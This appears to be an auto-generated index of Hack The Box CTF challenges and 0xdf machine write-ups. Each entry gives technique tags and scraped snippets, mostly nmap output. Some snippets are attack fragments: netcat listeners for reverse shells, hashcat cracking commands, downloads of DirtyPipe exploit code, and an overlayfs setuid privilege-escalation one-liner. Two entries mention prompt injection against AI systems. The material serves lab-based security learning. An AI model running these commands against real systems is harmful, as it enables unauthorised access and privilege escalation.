  - `Ruby class pollution => Curl gopher SSRF => GRPC protocol => Command injection`
  - `Oauth CSRF -> self XSS via CSTI in vueJS -> Cookie overflow -> Postgres RCE with only SELECT query`
  - `Code injection through SSRF caused by handler confusion in outdated Apache`
  - `CSRF on POST endpoint via PHP json bug => DOM purify bypass XSS => Account Takeover => RFI via FTP => RCE`
  - `Prompt injection to bypass sensitive information filtering`
  - `base64 and reversed password`
  - `Heap overflow and tcache poisoning`
  - `Using bad macros usage to leak PIE and bypass the canary, overwriting return address to reach shell function`

## 2025
- Source : `tf-events/README.md` — https://github.com/hackthebox/bug-bounty-ctf
  - `JS Analysis, Client Side Prototype Pollution, JSON Injection, CSP Bypass, XSS`
  - `Secret Key Disclosure, JWT`
  - `Server Side Template Injection`
  - `Graphql Introspection, IDOR, Bypass 2FA, Graphql Batching Attack, Account Takeover`

## 2025
- Source : `tf-events/README.md` — https://github.com/hackthebox/business-ctf-2025
- Techniques indexées : 1,000+ teams
  - `AWS Lambda misconfiguration leading to code injection and RCE`
  - `Chained Buffer Overflow & Format string attack`
  - `.bss buffer overflow`
  - `prompt injection and Agentic AI tool misuse to exploit a file read vulnerability`
  - `AWS metadata SSRF to credential stealing`
  - `Off-by-null to RCE`
  - `Scrambled Payload`
  - `chaining Self XSS with Session Fixation via CRLF injection for account takeover.`

## 2025
- Source : `tf-events/README.md` — https://github.com/hackthebox/stack-smash-2025
  - `Abusing a logical bug in strcmp to bypass the check with a negative value.`
  - `Get complete program control and obtain a shell using a File Struct exploit involving vtables.`

## 2025
- Source : `tf-events/README.md` — https://github.com/hackthebox/university-ctf-2025
- Techniques indexées : 2,000+ teams
  - `Identify and exploit an Arbitrary Option Update vulnerability in a custom WordPress plugin to escalate privileges, then achieve Remote Code Execution (RCE) to retrieve the flag.`

## Absolute
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/05/27/htb-absolute.html
- Techniques indexées : windows, iis, crackmapexec, ldapsearch, dnsenum, feroxbuster, exiftool, username-anarchy
  - `git clone https://github.com/ShutdownRepo/impacket.git impacket-dacl`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-21 06:36 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-21 06:37 EDT`
  - `hashcat d.klay.hash /usr/share/wordlists/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Bloodhound-Python`
  - `I’ll upload the data into Bloodhound, and find d.klay, marking them as owned:`
  - `Nmap scan report for <IP>`

## Academy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/27/htb-academy.html
- Techniques indexées : ubuntu, php, laravel, vhosts, gobuster, cve-2018-15133, deserialization, metasploit
  - `That error message tells me that it’s trying to interpret something that’s in the payload string from within PHP. My solution was to base64 encode the payload:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-09 06:26 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-09 06:27 EST`
  - `I was too lazy to set up certificates for the OpenSSL reverse shell described in the post, so I changed the payload to my own reverse shell. At first I tried:`
  - `The Metasploit exploit and other post talk about putting the payload into the`
  - `sudo nc -lnvp 443`
  - `found three open TCP ports, SSH (22) and HTTP (80), and 33060:`
  - `Nmap scan report for <IP>`

## Access
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/02/htb-access.html
- Techniques indexées : mdbtools, readpst, mutt, telnet, runas, cached-creds, dpapi, mimikatz
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-22 06:41 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-22 06:43 EDT`
  - `git clone https://github.com/samratashok/nishang.git`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.51 seconds`
  - `nmap/scripts <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Active
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/12/08/htb-active.html
- Techniques indexées : active-directory, gpp, group-policy-preferences, gpp-decrypt, smb, smbmap, smbclient, enum4linux
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-28 21:35 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-28 21:37 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-28 21:40 EDT`
  - `shows we are dealing with a Windows 2008 R2 system, that is an Active Directory Domain Controller:`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.98 seconds`
  - `000 -oA nmap/scripts <IP>`

## Acute
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/07/16/htb-acute.html
- Techniques indexées : feroxbuster, powershell-web-access, exiftool, meterpreter, metasploit, msfvenom, defender, defender-bypass-directory
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-06 00:39 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-06 00:42 UTC`
  - `/opt/hashcat-6.2.5/hashcat.bin acute-pc01.hashes /usr/share/wordlists/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.54 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Administrator
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/04/19/htb-administrator.html
- Techniques indexées : assume-breach, active-directory, netexec, evil-winrm, bloodhound, bloodhound-python, bloodhound-ce, genericall
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-15 22:14 GMT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-15 22:16 GMT`
  - `Python Bloodhound collector`
  - `bloodhound-python`
  - `I’ll start Bloodhound-CE in a Docker container (see my`
  - `The following 37 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `git clone https://github.com/ShutdownRepo/targetedKerberoast.git`

## Admirer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/09/26/htb-admirer.html
- Techniques indexées : debian, gobuster, robots-text, source-code, adminer, mysql, credentials, sudo
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-04 14:29 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-04 14:30 EDT`
  - `Now I’ll run this exploit with two commands. Upload it to Admirer with`
  - `wget <IP>/exploit.py`
  - `found three open TCP ports, FTP (21), SSH (22), and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## AdmirerToo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/28/htb-admirertoo.html
- Techniques indexées : feroxbuster, vhosts, wfuzz, adminer, cve-2021-21311, ssrf, adminer-oneclick-login, opentsdb
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-12-15 11:23 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-12-15 11:26 EST`
  - `There’s a POC in the exploit description using legacy Python to do the redirect. I did something similar in`
  - `Is a successful SSRF exploit.`
  - `CVE-2021-25294 is a PHP object injection vulnerability that leads to file write.`
  - `to send an email by brute forcing SSH. To exploit the`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`

## Aero
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/09/28/htb-aero.html
- Techniques indexées : windows, windows11, iis-arr, feroxbuster, themebleed, cve-2023-38146, msstyles, dll
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-09-26 22:58 EDT`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.54 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 9.34 seconds`
  - `Towards the bottom there’s a form to upload custom themes:`
  - `extensions. If I try to upload an image, it reject it based on file extension (or so it says):`
  - `, and upload it, and it takes:`

## Agile
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/08/05/htb-agile.html
- Techniques indexées : ubuntu, flask, python, feroxbuster, file-read, werkzeug, werkzeug-debug, flask-debug-pin
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-07-28 13:06 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-07-28 13:16 EDT`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for superpass.htb (<IP>)`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.26 seconds`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)`

## AI
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/01/25/htb-ai.html
- Techniques indexées : gobuster, text2speech, flite, sqli, tomcat, jdwp, jdb, jwdp-shellifier
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-10 14:22 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-11-10 14:24 EST`
  - `I can use SSH tunnels to see the page on 8080. I’ll hit enter a couple times in my SSH session, and then`
  - `shows two ports, HTTP on TCP 80 and SSH on TCP 22:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.35 seconds`

## Alert
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/03/22/htb-alert.html
- Techniques indexées : ffuf, subdomain, markdown-to-html, feroxbuster, html-injection, xss, phishing, python
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-19 16:39 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-19 16:40 UTC`
  - `There’s also two requests at my Python webserver showing the HTML injection and XSS worked:`
  - `I’ll upload that, and send the link to the admin, and the following request reaches my Python webserver:`
  - `hashcat albert.hash`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `netexec ssh alert.htb`
  - `finds two open TCP ports, SSH (22) and HTTP (80), as well as a filtered port (12227):`

## Altered
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/30/htb-altered.html
- Techniques indexées : uhc, laravel, php, type-juggling, password-reset, wfuzz, bruteforce, feroxbuster
  - `wget https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-1.c`
  - `wget https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-2.c`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-30 10:27 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-30 10:28 UTC`
  - `If I think about the code on the server, I expect it to take the id, prepend or append some extra data, and take a hash, and then compare that hash to`
  - `This is important because if I send in something like a SQL injection payload, it can’t go in an integer field, but it fits fine into a string.`
  - `exploit-1 exploit-1.c`
  - `I’ll run a Python webserver in that directory, and fetch the exploit from Altered:`

## Ambassador
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/01/28/htb-ambassador.html
- Techniques indexées : feroxbuster, grafana, searchsploit, cve-2021-43798, file-read, directory-traversal, consul, msfconsole
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-15 17:58 UTC`
  - `I’ll use my SSH session to create a tunnel listening on 8500 on my host forwarding through the SSH session to 8500 on Ambassador (`
  - `finds four open TCP ports, SSH (22), two HTTP (80, 3000), and MySQL (3306):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.74 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`

## Analysis
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/06/01/htb-analysis.html
- Techniques indexées : windows, netexec, ffuf, subdomain, feroxbuster, upload, webshell, hta
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-29 14:05 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-29 14:10 EDT`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 9.10 seconds`
  - `2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 288.91 seconds`
  - `netexec smb <IP>`

## Analytics
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/03/23/htb-analytics.html
- Techniques indexées : ffuf, subdomain, feroxbuster, metabase, cve-2023-38646, burp, burp-repeater, docker
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-03-14 01:25 EDT`
  - `Searching for “Metabase exploit” returns a bunch of references to CVE-2023-38646:`
  - `python cve-2023-38646.py`
  - `setcap cap_setuid+eip l/python3;mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" && u/python3 -c 'import os;os.setuid(0);os.system("id")'`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 8.13 seconds`

## Antique
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/03/htb-antique.html
- Techniques indexées : printer, jetdirect, telnet, python, snmp, snmpwalk, tunnel, chisel
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-02 00:47 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-02 00:50 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-02 10:22 UTC`
  - `wget https://github.com/jpillora/chisel/releases/download/v1.7.7/chisel_1.7.7_linux_amd64.gz`
  - `/opt/hashcat-6.2.5/hashcat.bin`
  - `And upload it to Antique using a Python webserver on my host and`
  - `python3 CVE-2021-4034.py`
  - `scans/nmap-alltcp <IP>`

## Anubis
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/01/29/htb-anubis.html
- Techniques indexées : iis, crackmapexec, vhosts, wfuzz, feroxbuster, ssti, xss, certificate
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-21 18:06 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-01-21 18:11 EST`
  - `. This is a form of server-side template injection (SSTI).`
  - `and finding SQL injection. Now that I found a crash, I can play with different combinations of these characters until I isolate that it’s the ASP injection.`
  - `proxychains curl softwareportal.windcorp.htb`
  - `ProxyChains-3.1 (http://proxychains.sf.net)`
  - `The hash is a NetNTLMv2, and matches that format (mode 5600) on the Hashcat`
  - `proxychains smbclient`

## Apocalyst
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/09/htb-apocalyst.html
- Techniques indexées : wordpress, wpscan, gobuster, wfuzz, steghide, passwd
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-04 17:48 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-04 17:49 EST`
  - `sudo nc -lnvp 443`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.07 seconds`

## Appsanity
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/03/09/htb-appsanity.html
- Techniques indexées : tls, ffuf, vhosts, subdomain, windows, aspx, dotnet, feroxbuster
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-28 14:02 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-02-28 14:04 EST`
  - `cookie, which suggests this is an ASP .NET application. That cookie does get set while browsing around the site.`
  - `and get it to still upload. I’ll not change the payload, but only the form data`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.68 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 108.57 seconds`

## APT
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/04/10/htb-apt.html
- Techniques indexées : ipv6, rpc, ioxidresolver, active-directory, domain-controller, crackmapexec, hashcat, secretsdump
  - `git clone https://github.com/SecureAuthCorp/impacket.git`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-02 11:34 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-02 12:44 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-02 12:46 EDT`
  - `That hash matches “PKZIP (Compressed Multi-File)”, or more 17220, on the Hashcat`
  - `Given that henry.vinson has an account in both AD environments, perhaps I can auth as that account using the hash from the backup. Unfortunately, the hash doesn’t work:`
  - `I’ll need to run this out of the same directory as it locally imports some crypto stuff, and I’ll use legacy Python, as those libraries choke otherwise. It finds a hash that works:`
  - `/etc/responder/Responder.conf`

## Aragog
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/07/21/htb-aragog.html
- Techniques indexées : xxe, ssh, pspy, wordpress, cron
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-21 08:17 EDT`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-21 08:18 EDT`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-21 08:19 EDT`
  - `XXE Exploit / User Shell`
  - `headers1 = { 'Cookie':'wordpress_test_cookie=WP Cookie check' }`
  - `Aragog provided a chance to play with XML External Entity (XXE) vulnerabilities, as well as a chance to modify a running website to capture user credentials.`
  - `Initial scans show ftp, ssh, and http:`
  - `nmap/alltcp <IP>`

## Arctic
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/05/19/htb-arctic.html
- Techniques indexées : coldfusion, javascript, searchsploit, jsp, upload, metasploit, directory-traversal, crackstation
  - `git clone https://github.com/AonCyberLabs/Windows-Exploit-Suggester.git`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-13 06:42 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-13 06:43 EDT`
  - `"Upload succeeded! Executing payload..."`
  - `There’s two things I need to set to get this upload to work, and both are set in the MSF exploit. First, I can’t have the filename end in`
  - `Path 2: Leak Hash, Upload JSP`
  - `Directory Traversal / Password Hash Leak`
  - `/opt/Windows-Exploit-Suggester/windows-exploit-suggester.py`

## Ariekei
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/20/htb-ariekei.html
- Techniques indexées : vhosts, wfuzz, youtube, waf, feroxbuster, cgi, shellshock, cve-2014-6271
  - `/opt/hashcat-6.2.5/hashcat.bin spanishdancer.hash /usr/share/wordlists/rockyou.txt`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-14 00:39 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-14 00:40 UTC`
  - `listening on 443 and upload that new payload, and a shell returns:`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `finds three open TCP ports, two SSH (22, 1022) and HTTPS (443):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Arkham
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/08/10/htb-arkham.html
- Techniques indexées : gobuster, faces, jsf, deserialization, smb, smbclient, smbmap, luks
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-16 15:13 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-16 15:18 EDT`
  - `So it must be a firewall preventing me from accessing it from the internet. I’ll upload chisel (for more details check out my previous`
  - `git clone https://github.com/GreatSCT/GreatSCT.git`
  - `upload nc.dll srrstr.dll`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.39 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Armageddon
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/07/24/htb-armageddon.html
- Techniques indexées : ubuntu, drupal, drupalgeddon2, searchsploit, webshell, upload, hashcat, mysql
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-26 06:49 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-03-26 06:50 EDT`
  - `hashcat -m 7900 brucetherealadmin-hash /usr/share/wordlists/rockyou.txt`
  - `. This isn’t the vulnerability here, but they used a malicious snap package to exploit the Dirty Sock exploit, and I remember playing with Dirty Sock on HTB and writing`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Artificial
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/10/25/htb-artificial.html
- Techniques indexées : ubuntu, tensorflow, feroxbuster, deserialization, crackstation, backrest, restic
  - `The exploit post notes that in a real attack scenario the exploit payload would be mixed in with a lot of legit layers making it harder to spot.`
  - `The hash doesn’t look like a standard bcrypt hash, but rather base64 data. I’ll try decoding it, and it works:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-25 16:57 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-06-18 16:57 UTC`
  - `It makes sense that this site would be in Python given the use of AI models and models exported from Python.`
  - `=> [internal] load metadata for docker.io/library/python:3.8-slim 0.6s`
  - `=> [1/4] FROM docker.io/library/python:3.8-slim@sha256:1d52838af602b4b5a831beb13a0e4d073280665ea7be7f69ce2382f 0.0s => CACHED [2/4] WORKDIR /code 0.0s`
  - `=> CACHED [3/4] RUN apt-get update && apt-get install -y curl && curl -k -LO https://files.pythonhoste 0.0s`

## Atom
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/07/10/htb-atom.html
- Techniques indexées : xampp, redis, reverse-engineering, portable-kanban, smbmap, smbclient, crackmapexec, feroxbuster
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-18 08:35 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-18 08:40 EDT`
  - `on the server, it seems logical that exploit also works with the payload remotely. I’ll create another YAML file:`
  - `Alternatively, it’s not a big jump to modify the Python script from the exploit to something like:`
  - `Nmap scan report for atom.htb (<IP>)`
  - `Nmap done: 1 IP address (1 host up) scanned in 113.47 seconds`
  - `scans/nmap-tcpscripts <IP>`
  - `80/tcp open http Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1j PHP/7.3.27)`

## Attended
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/08/htb-attended.html
- Techniques indexées : smtp, stmp-user-enum, swaks, phishing, vim, cve-2019-12735, vim-modelines, firewall
  - `python upload.py attachments/ping-ssh.config /home/shared/ping-ssh.config`
  - `python upload.py attachments/key-ssh.config /home/shared/key-ssh.config`
  - `My first attempt was to create a Python script that would generate the payload, then create an email and attach the payload, and send it, and then handle the response:`
  - `An SSH config file defines a given SSH connection. For example, if you regularly had to connect to a given host on a nonstandard port and with a SSH key that isn’t in your`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-29 12:08 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-04-29 12:10 EDT`
  - `openssl base64`
  - `python upload.py cmdrunner.py /tmp/cmdrunner.py`

## Authority
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/12/09/htb-authority.html
- Techniques indexées : windows, iis, smb, netexec, smbclient, dig, dns, feroxbuster
  - `Starting Nmap 7.93 ( https://nmap.org ) at 2023-11-23 15:03 EST`
  - `Starting Nmap 7.93 ( https://nmap.org ) at 2023-11-23 15:13 EST`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `python PassTheCert/Python/passthecert.py`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.53 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Awkward
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/02/25/htb-awkward.html
- Techniques indexées : webpack, vuejs, wfuzz, auth-bypass, jwt, jwt-io, burp, burp-repeater
  - `endpoint fails with a JWT error with the cookie set as “0xdf”, if I submit without the cookie at all, it returns “Invalid user”:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-10-14 15:12 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-10-14 15:13 UTC`
  - `The response is a 500 Internal Server Error, which shows the error message complaining about a malformed JWT (which makes sense as the value is just “0xdf” which is not a JWT):`
  - `Thus far, I’ve noted that the status endpoint seems to work with my fake cookie, but the others throw malformed JWT errors.`
  - `The following 8 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `endpoint. I’ll send that request to Burp Repeater (with or without a valid token) and change the GET parameter to be my IP instead of the store domain, and send it:`

## Axlle
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/11/16/htb-axlle.html
- Techniques indexées : windows, subdomain, netexec, feroxbuster, xll, phishing, visual-studio, dll
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-26 08:57 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-26 08:59 EDT`
  - `Bloodhound-Python`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.62 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 306.17 seconds`

## Baby
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/19/htb-baby.html
- Techniques indexées : vulnlab, windows, active-directory, netexec, netexec-ldap-query, password-spray, netexec-change-password, backup-operators
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-18 00:41 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-18 00:43 UTC`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.61 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 48.36 seconds`
  - `netexec smb <IP>`

## BabyTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/26/htb-babytwo.html
- Techniques indexées : vulnlab, windows, active-directory, netexec, netexec-hosts, smb, netexec-spider-plus, lnk
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-26 10:58 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-26 11:00 UTC`
  - `BloodHound-CE Docker`
  - `git clone https://github.com/Hackndo/pyGPOAbuse.git`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.00 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Backdoor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/23/htb-backdoor.html
- Techniques indexées : wordpress, wpscan, feroxbuster, exploit-db, directory-traversal, ebooks-download, proc, bash
  - `0 exploit/multi/gdb/gdb_server_exec 2014-08-24 great No GDB Server Remote Payload Execution`
  - `1 exploit/linux/local/ptrace_sudo_token_priv_esc 2019-03-24 excellent Yes ptrace Sudo Token Privilege Escalation`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-20 16:53 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-20 16:55 UTC`
  - `msf6 exploit(multi/gdb/gdb_server_exec) >`
  - `Module options (exploit/multi/gdb/gdb_server_exec):`
  - `Parallelizing Bash and Python`
  - `finds three open TCP ports, SSH (22), HTTP (80), and something unknown on 1337:`

## Backend
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/12/htb-backend.html
- Techniques indexées : api, json, uvicorn, feroxbuster, wfuzz, swagger, fastapi, python
  - `The token looks to be a JWT token (though it could be a flask cookie). The quickest way to check is to drop it into`
  - `My preferred way to forge JWT tokens is with the PyJWT library in a Python terminal. I’ll drop in and save my strings to variables:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-11 15:24 UTC`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.92 seconds`

## BackendTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/02/htb-backendtwo.html
- Techniques indexées : uhc, uvicorn, python, api, json, jq, wfuzz, feroxbuster
  - `field will just do nothing as that’s not a column in the DB. The only way I know of at the moment to get this into the JWT is to get the JWT secret and forge my own token.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-26 19:43 UTC`
  - `The token is a JWT. Dropping it into`
  - `now, it still says false. I suspect that the user’s admin capabilities are stored in their JWT token, and not checked against the DB on each query.`
